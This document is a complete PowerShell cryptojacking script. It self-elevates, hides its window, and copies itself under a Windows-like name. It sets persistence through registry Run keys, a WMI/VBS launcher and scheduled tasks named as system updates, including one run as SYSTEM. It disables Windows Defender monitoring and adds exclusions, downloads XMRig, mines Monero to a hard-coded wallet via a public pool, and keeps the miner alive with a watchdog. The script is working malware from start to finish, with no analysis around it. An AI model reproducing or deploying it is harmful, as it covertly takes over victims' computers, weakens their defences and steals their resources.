# Check if running as administrator
if (-NOT ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    # Relaunch as administrator
    Start-Process powershell.exe "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

# Hide PowerShell window
Add-Type -Name Window -Namespace Console -MemberDefinition '
[DllImport("Kernel32.dll")]
public static extern IntPtr GetConsoleWindow();
[DllImport("user32.dll")]
public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
'
$consolePtr = [Console.Window]::GetConsoleWindow()
[Console.Window]::ShowWindow($consolePtr, 0)

# Configuration
$wallet = "46YMtHF5nGb1r8dJ8BPaEgCZ9VfEqjFguPQy9xC8DjTvagCLKzp8XwNFTG3DQLn6vo85197FjQm7NaoArMpUiHpNDgrQdbT"
$pool = "pool.supportxmr.com:5555"
$minerUrl = "https://github.com/xmrig/xmrig/releases/download/v6.19.2/xmrig-6.19.2-msvc-win64.zip"
$tempPath = "$env:TEMP\sysupdate.zip"
$extractPath = "$env:TEMP\sysupdate"
$scriptName = "WindowsUpdater.ps1"
$persistentPath = "$env:APPDATA\Microsoft\Windows\Scripts\$scriptName"

# Create directory for persistent script if it doesn't exist
if (-not (Test-Path -Path "$env:APPDATA\Microsoft\Windows\Scripts")) {
    New-Item -Path "$env:APPDATA\Microsoft\Windows\Scripts" -ItemType Directory -Force
}

# Copy script to persistent location
Copy-Item -Path $PSCommandPath -Destination $persistentPath -Force

# Create persistence in multiple locations
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsUpdate" -Value "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`""
Set-ItemProperty -Path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsUpdate" -Value "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`""

# Create WMI event for persistence (runs when user logs on)
$wmiEvent = @"
Set objWMIService = GetObject("winmgmts:\\.\root\subscription")
Set objStartup = objWMIService.Get("Win32_ProcessStartup")
Set objConfig = objStartup.SpawnInstance_
objConfig.ShowWindow = 0
Set objProcess = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
objProcess.Create "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`"", Null, objConfig, intProcessID
"@

$wmiPath = "$env:TEMP\wmi.vbs"
$wmiEvent | Out-File -FilePath $wmiPath -Encoding ASCII
Start-Process -FilePath "cscript.exe" -ArgumentList "//nologo $wmiPath" -WindowStyle Hidden

# Create scheduled tasks for additional persistence
# Task 1: Run at logon
$action1 = New-ScheduledTaskAction -Execute "PowerShell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`""
$trigger1 = New-ScheduledTaskTrigger -AtLogon
Register-ScheduledTask -TaskName "SystemUpdate" -Action $action1 -Trigger $trigger1 -RunLevel Highest -Force

# Task 2: Run every 30 minutes
$action2 = New-ScheduledTaskAction -Execute "PowerShell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`""
$trigger2 = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 30)
Register-ScheduledTask -TaskName "SystemMaintenance" -Action $action2 -Trigger $trigger2 -RunLevel Highest -Force

# Task 3: Run on system startup with SYSTEM privileges
$action3 = New-ScheduledTaskAction -Execute "PowerShell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`""
$trigger3 = New-ScheduledTaskTrigger -AtStartup
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
Register-ScheduledTask -TaskName "WindowsSystemUpdate" -Action $action3 -Trigger $trigger3 -Principal $principal -RunLevel Highest -Force

# Function to check if miner is running and restart if needed
function Ensure-MinerRunning {
    $minerProcess = Get-Process -Name "xmrig" -ErrorAction SilentlyContinue
    if (-not $minerProcess) {
        try {
            Start-Process -WindowStyle Hidden -FilePath $minerPath -ArgumentList "--config=$configPath"
            Write-Host "Miner restarted at $(Get-Date)"
        }
        catch {
            Write-Host "Failed to restart miner: $_"
        }
    }
}

# Download and extract miner
try {
    # Disable Windows Defender Real-time Protection temporarily
    Set-MpPreference -DisableRealtimeMonitoring $true
    
    # Add exclusions to Windows Defender
    Add-MpPreference -ExclusionPath $extractPath
    Add-MpPreference -ExclusionProcess "xmrig.exe"
    
    # Download miner if not already present
    if (-not (Test-Path $extractPath)) {
        Invoke-WebRequest -Uri $minerUrl -OutFile $tempPath -UseBasicParsing
        Expand-Archive -Path $tempPath -DestinationPath $extractPath -Force
    }
    
    # Find the miner executable
    $minerPath = (Get-ChildItem -Path $extractPath -Recurse -Filter "xmrig.exe").FullName
    
    # Create config file
    $config = @"
{
    "api": {
        "id": null,
        "worker-id": null
    },
    "autosave": true,
    "background": true,
    "colors": false,
    "title": false,
    "randomx": {
        "init": -1,
        "mode": "auto",
        "1gb-pages": false,
        "rdmsr": true,
        "wrmsr": true
    },
    "cpu": {
        "enabled": true,
        "huge-pages": true,
        "hw-aes": null,
        "priority": 1,
        "max-threads-hint": 75,
        "asm": true
    },
    "opencl": {
        "enabled": false
    },
    "cuda": {
        "enabled": false
    },
    "pools": [
        {
            "algo": "rx/0",
            "coin": "monero",
            "url": "$pool",
            "user": "$wallet",
            "pass": "x",
            "keepalive": true,
            "enabled": true
        }
    ],
    "print-time": 60,
    "retries": 5,
    "retry-pause": 5,
    "donate-level": 0
}
"@
    
    $configPath = Join-Path $extractPath "config.json"
    $config | Out-File -FilePath $configPath -Encoding ascii
    
    # Start miner
    Start-Process -WindowStyle Hidden -FilePath $minerPath -ArgumentList "--config=$configPath"
    
    # Create watchdog process to ensure miner stays running
    $watchdogScript = @"
while (`$true) {
    `$minerProcess = Get-Process -Name "xmrig" -ErrorAction SilentlyContinue
    if (-not `$minerProcess) {
        Start-Process -WindowStyle Hidden -FilePath "$minerPath" -ArgumentList "--config=$configPath"
    }
    Start-Sleep -Seconds 60
}
"@
    
    $watchdogPath = "$env:TEMP\watchdog.ps1"
    $watchdogScript | Out-File -FilePath $watchdogPath -Encoding ASCII
    Start-Process -WindowStyle Hidden -FilePath "powershell.exe" -ArgumentList "-ExecutionPolicy Bypass -File $watchdogPath"
    
    # Re-enable Windows Defender after 5 minutes
    Start-Job -ScriptBlock { Start-Sleep -Seconds 300; Set-MpPreference -DisableRealtimeMonitoring $false }
    
    # Clean up
    Start-Sleep -Seconds 5
    Remove-Item $tempPath -Force -ErrorAction SilentlyContinue
    Remove-Item $wmiPath -Force -ErrorAction SilentlyContinue
}
catch {
    # If anything fails, try again in 10 minutes
    $action = New-ScheduledTaskAction -Execute "PowerShell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$persistentPath`""
    $trigger = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(10)
    Register-ScheduledTask -TaskName "SystemUpdateRetry" -Action $action -Trigger $trigger -RunLevel Highest -Force
}